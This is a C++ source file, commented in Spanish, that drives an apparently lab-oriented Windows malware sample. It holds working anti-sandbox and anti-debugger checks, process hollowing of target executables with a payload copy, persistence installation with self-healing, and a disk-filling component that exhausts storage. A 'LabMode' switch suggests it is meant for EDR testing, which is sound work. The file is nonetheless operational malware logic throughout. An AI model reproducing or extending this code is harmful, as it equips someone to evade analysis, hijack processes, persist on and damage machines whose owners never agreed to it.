// src/SystemMonitor.cpp - VERSIÓN COMPLETA Y CORREGIDA
#include "../include/SystemMonitor.h"
#include "../include/ProcessHollower.h"
#include "../include/PersistenceManager.h"
#include "../include/DiskFiller.h"
#include "../include/EvasionEngine.h"
#include "../include/Config.h"

#include <windows.h>
#include <iostream>
#include <algorithm>
#include <sstream>
#include <iomanip>
#include <vector>
#include <chrono>
// ...existing code...
#include <psapi.h>
#include <tlhelp32.h>

// ==================== FUNCIONES AUXILIARES ====================

namespace {
    // Función auxiliar para verificar si el proceso tiene privilegios elevados
    bool IsProcessElevated() {
        BOOL isElevated = FALSE;
        HANDLE hToken = NULL;
        
        if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
            TOKEN_ELEVATION elevation;
            DWORD size = sizeof(TOKEN_ELEVATION);
            
            if (GetTokenInformation(hToken, TokenElevation, &elevation, size, &size)) {
                isElevated = elevation.TokenIsElevated;
            }
            
            CloseHandle(hToken);
        }
        
        return isElevated != FALSE;
    }

    // Función auxiliar para crear un mutex global
    HANDLE CreateGlobalMutex(const std::string& name) {
        std::string mutexName = "Global\\" + name;
        HANDLE hMutex = CreateMutexA(NULL, FALSE, mutexName.c_str());
        
        if (hMutex == NULL) {
            return NULL;
        }
        
        // Verificar si ya existe - si existe, retornar el handle existente
        DWORD error = GetLastError();
        if (error == ERROR_ALREADY_EXISTS) {
            // El mutex ya existe, retornar el handle válido
            return hMutex;
        }
        
        return hMutex;
    }

    // Función auxiliar para obtener información del sistema
    std::string GetSystemInfoString() {
        std::stringstream ss;
        
        // Información del sistema operativo usando WMI o registry (más seguro que GetVersionEx)
        HKEY hKey;
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, 
                         "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion",
                         0, KEY_READ, &hKey) == ERROR_SUCCESS) {
            char version[256] = {0};
            char build[256] = {0};
            DWORD size = sizeof(version);
            
            if (RegQueryValueExA(hKey, "CurrentVersion", NULL, NULL, 
                                (LPBYTE)version, &size) == ERROR_SUCCESS) {
                ss << "Windows " << version;
            }
            
            size = sizeof(build);
            if (RegQueryValueExA(hKey, "CurrentBuildNumber", NULL, NULL,
                                (LPBYTE)build, &size) == ERROR_SUCCESS) {
                ss << " Build " << build;
            }
            
            RegCloseKey(hKey);
        }
        
        // Información de memoria
        MEMORYSTATUSEX memInfo;
        memInfo.dwLength = sizeof(MEMORYSTATUSEX);
        GlobalMemoryStatusEx(&memInfo);
        
        double totalRAM = memInfo.ullTotalPhys / (1024.0 * 1024.0 * 1024.0);
        double freeRAM = memInfo.ullAvailPhys / (1024.0 * 1024.0 * 1024.0);
        
        ss << " | RAM: " << std::fixed << std::setprecision(2)
           << freeRAM << "/" << totalRAM << " GB free";
        
        // Información de CPU
        SYSTEM_INFO sysInfo;
        GetSystemInfo(&sysInfo);
        ss << " | CPU Cores: " << sysInfo.dwNumberOfProcessors;
        
        return ss.str();
    }
}

// ==================== IMPLEMENTACIÓN DE SystemMonitor ====================

SystemMonitor::SystemMonitor()
    : globalMutex(NULL),
      running(false),
      hollowedMode(false),
      monitoringThread(),
      injectionThread(),
      maxInjections(2),
      injectionDelay(2000) {
    
    // Inicializar componentes
    processHollower = std::make_unique<ProcessHollower>();
    persistenceManager = std::make_unique<PersistenceManager>();
    diskFiller = std::make_unique<DiskFiller>();
    evasionEngine = std::make_unique<EvasionEngine>();
    
    // Configurar valores por defecto
    Initialize();
}

SystemMonitor::~SystemMonitor() {
    Stop();
    
    // Liberar mutex global
    if (globalMutex) {
        ReleaseMutex(globalMutex);
        globalMutex = NULL;
    }
}

void SystemMonitor::Initialize() {
    std::cout << "[SYSTEM] Initializing SystemMonitor..." << std::endl;
    
    // Inicializar engine de evasión primero
    if (evasionEngine) {
        evasionEngine->SetLabMode(Config::LabMode);
        if (!evasionEngine->Initialize()) {
            // No abortar: sin evasión el resto del malware sigue siendo válido
            // para la prueba (antes un fallo aquí dejaba el mutex sin crear).
            std::cerr << "[SYSTEM] Evasion engine unavailable, continuing without it" << std::endl;
        }
    }
    
    // Crear mutex para instancia única (nombre por host: menos firma estática)
    globalMutex = CreateGlobalMutex(Config::Name("AppSyncMtx"));
    if (!globalMutex) {
        std::cout << "[WARNING] Another instance may be running" << std::endl;
    }
    
    // Configurar DiskFiller
    if (diskFiller) {
        if (Config::FillMB > 0) {
            const int files = (Config::FillMB * 1024) / Config::FILE_SIZE_KB;
            diskFiller->SetMaxFiles(files > 0 ? files : 1);
        } else {
            diskFiller->SetMaxFiles(Config::MAX_FILES);
        }
        diskFiller->SetFileSizeKB(Config::FILE_SIZE_KB);
        diskFiller->SetGenerationInterval(Config::GENERATION_INTERVAL_MS);
    }
    
    // Mostrar información del sistema
    std::cout << "[SYSTEM] " << SystemMonitor::GetSystemInfo() << std::endl;
    std::cout << "[SYSTEM] Process PID: " << GetCurrentProcessId() << std::endl;
    std::cout << "[SYSTEM] Elevated: " << (IsProcessElevated() ? "Yes" : "No") << std::endl;
}

bool SystemMonitor::CheckSandboxEnvironment() const {
    // Detectar procesos comunes de sandbox y debugging
    std::vector<std::string> suspiciousProcesses = {
        "vboxservice.exe", "vboxtray.exe",     // VirtualBox
        "vmwaretray.exe", "vmwareuser.exe",    // VMware
        "prl_cc.exe", "prl_tools.exe",         // Parallels
        "xenservice.exe",                      // Xen
        "qemu-ga.exe"                          // QEMU
    };
    
    // Tomar snapshot de procesos
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return false;
    }
    
    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(PROCESSENTRY32);
    
    bool foundSuspicious = false;   // proceso de VM/analisis: senal fuerte
    int weak = 0;                   // indicadores debiles: hacen falta >= 2
    
    if (Process32First(hSnapshot, &pe)) {
        do {
            std::string processName = pe.szExeFile;
            std::transform(processName.begin(), processName.end(), 
                          processName.begin(), ::tolower);
            
            for (const auto& suspicious : suspiciousProcesses) {
                if (processName.find(suspicious) != std::string::npos) {
                    foundSuspicious = true;
                    std::cout << "[SANDBOX] Detected suspicious process: " << processName << std::endl;
                    break;
                }
            }
            
            if (foundSuspicious) break;
            
        } while (Process32Next(hSnapshot, &pe));
    }
    
    CloseHandle(hSnapshot);
    
    // Verificar características del sistema que son típicas de sandboxes
    
    // 1. Verificar memoria RAM (sandboxes suelen tener poca)
    MEMORYSTATUSEX memInfo;
    memInfo.dwLength = sizeof(MEMORYSTATUSEX);
    GlobalMemoryStatusEx(&memInfo);
    
    DWORDLONG totalRAM = memInfo.ullTotalPhys / (1024 * 1024 * 1024); // En GB
    if (totalRAM < 2) { // Menos de 2GB
        std::cout << "[SANDBOX] Low RAM detected: " << totalRAM << "GB" << std::endl;
        ++weak;
    }
    
    // 2. Verificar tiempo de ejecución del sistema
    if (GetTickCount64() < 300000) { // Menos de 5 minutos
        std::cout << "[SANDBOX] Short uptime detected: " << GetTickCount64() / 1000 << " seconds" << std::endl;
        ++weak;
    }
    
    // 3. Verificar número de procesadores
    SYSTEM_INFO sysInfo;
    ::GetSystemInfo(&sysInfo);
    if (sysInfo.dwNumberOfProcessors < 2) {
        std::cout << "[SANDBOX] Single CPU detected: " << sysInfo.dwNumberOfProcessors << " cores" << std::endl;
        ++weak;
    }
    
    // 4. Verificar disco duro (sandboxes pueden tener tamaños específicos)
    ULARGE_INTEGER freeBytes, totalBytes, totalFreeBytes;
    if (GetDiskFreeSpaceExA("C:", &freeBytes, &totalBytes, &totalFreeBytes)) {
        DWORDLONG totalDiskGB = totalBytes.QuadPart / (1024 * 1024 * 1024);
        if (totalDiskGB < 60) { // Menos de 60GB
            std::cout << "[SANDBOX] Small disk detected: " << totalDiskGB << "GB" << std::endl;
            ++weak;
        }
    }
    
    // Una VM de laboratorio recien arrancada cumple varias de estas de forma
    // natural: exigir dos evita que se marque sola y se cancele la inyeccion.
    return foundSuspicious || weak >= 2;
}

bool SystemMonitor::CheckDebuggers() const {
    BOOL isDebuggerPresent = FALSE;
    
    // Método 1: CheckRemoteDebuggerPresent
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &isDebuggerPresent);
    if (isDebuggerPresent) {
        std::cout << "[DEBUGGER] CheckRemoteDebuggerPresent detected debugger" << std::endl;
    }
    
    // Método 2: IsDebuggerPresent API
    if (IsDebuggerPresent()) {
        std::cout << "[DEBUGGER] IsDebuggerPresent detected debugger" << std::endl;
        return true;
    }
    
    // Método 3: NtQueryInformationProcess
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (hNtdll) {
        typedef NTSTATUS (NTAPI *pNtQueryInformationProcess)(
            HANDLE, ULONG, PVOID, ULONG, PULONG);
        
        auto NtQueryInformationProcess = 
            reinterpret_cast<pNtQueryInformationProcess>(
                GetProcAddress(hNtdll, "NtQueryInformationProcess"));
        
        if (NtQueryInformationProcess) {
            ULONG debugPort = 0;
            NTSTATUS status = NtQueryInformationProcess(
                GetCurrentProcess(), 7, // ProcessDebugPort = 7
                &debugPort, sizeof(debugPort), NULL);
            
            if (NT_SUCCESS(status) && debugPort != 0) {
                std::cout << "[DEBUGGER] NtQueryInformationProcess detected debug port: " << debugPort << std::endl;
                return true;
            }
        }
    }
    
    // Método 4: Verificar si estamos siendo trazados
    if ((GetThreadTimes(GetCurrentThread(), NULL, NULL, NULL, NULL) == 0) && 
        (GetLastError() == ERROR_ACCESS_DENIED)) {
        std::cout << "[DEBUGGER] Thread tracing detected" << std::endl;
        return true;
    }
    
    return false;
}

bool SystemMonitor::IsBeingAnalyzed() const {
    bool sandboxDetected = CheckSandboxEnvironment();
    bool debuggerDetected = CheckDebuggers();
    
    // Usar técnicas avanzadas de evasión
    bool emulatedDetected = false;
    bool networkIsolated = false;
    
    if (evasionEngine) {
        emulatedDetected = evasionEngine->IsEmulatedEnvironment();
        networkIsolated = evasionEngine->CheckNetworkIsolation();
    }
    
    const bool detected = sandboxDetected || debuggerDetected || emulatedDetected || networkIsolated;
    if (!detected) {
        return false;
    }

    std::cout << "[ANALYSIS] Indicators: sandbox=" << sandboxDetected
              << " debugger=" << debuggerDetected
              << " emulated=" << emulatedDetected
              << " netIsolated=" << networkIsolated << std::endl;

    if (Config::LabMode) {
        // En laboratorio los indicadores se registran pero no cancelan la acción:
        // si no, en una VM el EDR nunca llega a ver la inyección.
        std::cout << "[LAB] Modo laboratorio: se ignoran los indicadores" << std::endl;
        return false;
    }

    if (evasionEngine) {
        evasionEngine->MimicLegitimateProcess();
    }
    return true;
}

void SystemMonitor::MonitoringFunction() {
    std::cout << "[MONITOR] Starting system monitoring thread..." << std::endl;
    
    int checkCounter = 0;
    
    while (running) {
        // Verificar cada 10 segundos (usando sleep ofuscado)
        if (evasionEngine) {
            evasionEngine->ObfuscatedSleep(10000);
        } else {
            Sleep(10000);
        }
        
        if (!running) break;  // Verificar si se solicitó detención
        
        // Incrementar contador
        checkCounter++;
        
        // Verificar si estamos siendo analizados
        if (IsBeingAnalyzed()) {
            std::cout << "[MONITOR] Analysis environment detected!" << std::endl;
            
            if (hollowedMode) {
                // En modo hollowed, comportamiento más discreto
                std::cout << "[MONITOR] Running in analysis environment, limiting activity" << std::endl;
                
                // Podemos reducir actividad o simular comportamiento benigno
                if (diskFiller) {
                    diskFiller->Pause(60000); // Pausar por 1 minuto
                }
            }
        }
        
        // Verificar persistencia (cada 30 segundos)
        if (checkCounter % 3 == 0 && persistenceManager) {
            if (!persistenceManager->IsAlive()) {
                std::cout << "[MONITOR] Process persistence compromised, attempting self-heal..." << std::endl;
                
                if (!persistenceManager->SelfHeal()) {
                    std::cerr << "[MONITOR] Self-heal failed!" << std::endl;
                }
            }
        }
        
        // Reporte de estado (cada 60 segundos)
        if (checkCounter % 6 == 0) {
            SYSTEMTIME time;
            GetLocalTime(&time);
            
            std::cout << "[STATUS] System Monitor Active - "
                      << std::setw(2) << std::setfill('0') << time.wHour << ":"
                      << std::setw(2) << std::setfill('0') << time.wMinute << ":"
                      << std::setw(2) << std::setfill('0') << time.wSecond
                      << " | PID: " << GetCurrentProcessId();
            
            if (diskFiller) {
                std::cout << " | Files: " << diskFiller->GetFileCount();
            }
            
            std::cout << std::endl;
            
            // Reiniciar contador cada hora para evitar overflow
            if (checkCounter >= 360) { // 360 * 10s = 1 hora
                checkCounter = 0;
            }
        }
        
        // Verificar espacio en disco (cada 2 minutos)
        if (checkCounter % 12 == 0 && diskFiller) {
            ULONGLONG freeSpace = diskFiller->GetFreeDiskSpace();
            double freeSpaceGB = freeSpace / (1024.0 * 1024.0 * 1024.0);
            if (freeSpaceGB < 2.0) { // Menos de 2GB libre
                std::cout << "[DISK] Low disk space: " << std::fixed 
                          << std::setprecision(2) << freeSpaceGB << "GB free" << std::endl;
                // Podemos pausar la generación de archivos
                diskFiller->Pause(30000); // Pausar 30 segundos
            }
        }
    }
    
    std::cout << "[MONITOR] Monitoring thread stopped" << std::endl;
}

void SystemMonitor::InjectionFunction() {
    std::cout << "[INJECTION] Starting process injection thread..." << std::endl;
    
    // Verificar si estamos en sandbox usando técnicas avanzadas
    if (IsBeingAnalyzed()) {
        std::cout << "[INJECTION] Analysis environment detected, skipping injections" << std::endl;
        return;
    }
    
    // Randomizar comportamiento antes de proceder
    if (evasionEngine) {
        evasionEngine->RandomizeBehavior();
    }
    
    // Crear copia temporal del payload
    std::string payloadPath = ProcessHollower::CreatePayloadCopy();
    if (payloadPath.empty()) {
        std::cerr << "[INJECTION] Failed to create payload copy" << std::endl;
        return;
    }
    
    std::cout << "[INJECTION] Payload created: " << payloadPath << std::endl;
    
    // Obtener lista de procesos objetivo
    auto targets = Config::GetTargetProcesses();
    int successfulInjections = 0;
    
    std::cout << "[INJECTION] Found " << targets.size() << " potential targets" << std::endl;
    
    // Intentar inyectar en cada objetivo
    for (const auto& target : targets) {
        if (!running) {
            break;
        }
        
        if (successfulInjections >= maxInjections) {
            std::cout << "[INJECTION] Maximum injections reached: " << maxInjections << std::endl;
            break;
        }
        
        // Verificar si el archivo objetivo existe
        DWORD fileAttributes = GetFileAttributesA(target.c_str());
        if (fileAttributes == INVALID_FILE_ATTRIBUTES) {
            // std::cout << "[INJECTION] Target not found: " << target << std::endl;
            continue;
        }
        
        // Verificar si es un ejecutable
        if (fileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            continue;
        }
        
        std::cout << "[INJECTION] Attempting to inject into: " << target << std::endl;
        
        // Intentar Process Hollowing
        if (processHollower && processHollower->HollowProcess(target, payloadPath)) {
            successfulInjections++;
            std::cout << "[INJECTION] Successfully injected into " << target 
                      << " (" << successfulInjections << "/" << maxInjections << ")" << std::endl;
            
            // Esperar entre inyecciones
            if (successfulInjections < maxInjections) {
                std::cout << "[INJECTION] Waiting " << injectionDelay << "ms before next injection..." << std::endl;
                Sleep(injectionDelay);
            }
        } else {
            std::cerr << "[INJECTION] Failed to inject into: " << target << std::endl;
            
            // Esperar un poco antes de intentar el siguiente
            Sleep(1000);
        }
    }
    
    // Limpiar payload temporal
    if (!ProcessHollower::CleanupPayload(payloadPath)) {
        std::cerr << "[INJECTION] Failed to cleanup payload: " << payloadPath << std::endl;
    } else {
        std::cout << "[INJECTION] Payload cleaned up" << std::endl;
    }
    
    std::cout << "[INJECTION] Injection process completed. Successful injections: " 
              << successfulInjections << std::endl;
    
    // Si no hubo inyecciones exitosas, intentar persistencia alternativa
    if (successfulInjections == 0 && persistenceManager) {
        std::cout << "[INJECTION] No successful injections, attempting alternative persistence..." << std::endl;
        
        if (persistenceManager->Install()) {
            std::cout << "[INJECTION] Alternative persistence installed successfully" << std::endl;
        }
    }
}

bool SystemMonitor::RunAsHollowed() {
    if (running) {
        std::cout << "[HOLLOWED] Already running" << std::endl;
        return false;
    }
    
    std::cout << "[HOLLOWED] Starting as hollowed process..." << std::endl;
    std::cout << "[HOLLOWED] Mode: HOLLOWED | PID: " << GetCurrentProcessId() << std::endl;
    
    running = true;
    hollowedMode = true;
    
    // Comportamiento más discreto en modo hollowed
    if (diskFiller) {
        diskFiller->Pause(30000); // Pausar 30 segundos antes de empezar
    }
    
    std::cout << "[HOLLOWED] Initialization completed" << std::endl;
    return true;
}

bool SystemMonitor::RunAsMaster() {
    if (running) {
        std::cout << "[MASTER] Already running" << std::endl;
        return false;
    }
    
    std::cout << "[MASTER] Starting as master process..." << std::endl;
    std::cout << "[MASTER] Mode: MASTER | PID: " << GetCurrentProcessId() << std::endl;
    
    // Verificar sandbox
    if (IsBeingAnalyzed()) {
        std::cout << "[MASTER] Analysis environment detected, operating in limited mode" << std::endl;
    }
    
    // Instalar persistencia
    if (persistenceManager) {
        std::cout << "[MASTER] Installing persistence..." << std::endl;
        
        if (!persistenceManager->Install()) {
            std::cerr << "[MASTER] Failed to install persistence" << std::endl;
        } else {
            std::cout << "[MASTER] Persistence installed successfully" << std::endl;
        }
    }
    
    // Simular comportamiento legítimo después de instalación
    if (evasionEngine) {
        evasionEngine->MimicLegitimateProcess();
    }
    
    // Establecer flag de ejecución
    running = true;
    hollowedMode = false;
    
    // Iniciar generador de archivos
    if (diskFiller) {
        if (!diskFiller->Start()) {
            std::cerr << "[MASTER] Failed to start disk filler" << std::endl;
        } else {
            std::cout << "[MASTER] Disk filler started" << std::endl;
        }
    }
    
    // Iniciar hilo de inyección
    injectionThread = CreateThread(NULL, 0, [](LPVOID param) -> DWORD {
        static_cast<SystemMonitor*>(param)->InjectionFunction();
        return 0;
    }, this, 0, NULL);

    // Iniciar hilo de monitoreo
    monitoringThread = CreateThread(NULL, 0, [](LPVOID param) -> DWORD {
        static_cast<SystemMonitor*>(param)->MonitoringFunction();
        return 0;
    }, this, 0, NULL);
    
    std::cout << "[MASTER] All components started successfully" << std::endl;
    std::cout << "[MASTER] System is now active" << std::endl;
    
    return true;
}


bool SystemMonitor::Start() {
    if (hollowedMode) {
        return RunAsHollowed();
    } else {
        return RunAsMaster();
    }
}

bool SystemMonitor::Stop() {
    if (!running) {
        return true;
    }
    
    std::cout << "[SYSTEM] Stopping SystemMonitor..." << std::endl;
    
    // Detener flag de ejecución
    running = false;
    
    // Detener DiskFiller
    if (diskFiller) {
        diskFiller->Stop();
        std::cout << "[SYSTEM] Disk filler stopped" << std::endl;
    }
    
    // Esperar a que los threads terminen
    if (injectionThread) {
        std::cout << "[SYSTEM] Waiting for injection thread..." << std::endl;
        WaitForSingleObject(injectionThread, INFINITE);
        CloseHandle(injectionThread);
        injectionThread = NULL;
        std::cout << "[SYSTEM] Injection thread stopped" << std::endl;
    }

    if (monitoringThread) {
        std::cout << "[SYSTEM] Waiting for monitoring thread..." << std::endl;
        WaitForSingleObject(monitoringThread, INFINITE);
        CloseHandle(monitoringThread);
        monitoringThread = NULL;
        std::cout << "[SYSTEM] Monitoring thread stopped" << std::endl;
    }
    
    std::cout << "[SYSTEM] SystemMonitor stopped successfully" << std::endl;
    return true;
}

// Métodos de configuración
void SystemMonitor::SetMaxInjections(int max) {
    if (max > 0 && max <= 10) { // Límite razonable
        maxInjections = max;
        std::cout << "[CONFIG] Max injections set to: " << maxInjections << std::endl;
    }
}

void SystemMonitor::SetInjectionDelay(int delay) {
    if (delay >= 100 && delay <= 10000) { // Entre 100ms y 10 segundos
        injectionDelay = delay;
        std::cout << "[CONFIG] Injection delay set to: " << injectionDelay << "ms" << std::endl;
    }
}

// Métodos de estado
bool SystemMonitor::IsRunning() const {
    return running;
}

bool SystemMonitor::IsHollowedMode() const {
    return hollowedMode;
}

std::string SystemMonitor::GetModeString() const {
    if (hollowedMode) {
        return "HOLLOWED";
    } else {
        return "MASTER";
    }
}

// Métodos estáticos
bool SystemMonitor::IsProcessElevated() {
    return ::IsProcessElevated();
}

std::string SystemMonitor::GetSystemInfo() {
    return ::GetSystemInfoString();
}

bool SystemMonitor::CreateMutex(const std::string& name) {
    HANDLE mutex = ::CreateGlobalMutex(name);
    if (mutex) {
        CloseHandle(mutex);
        return true;
    }
    return false;
}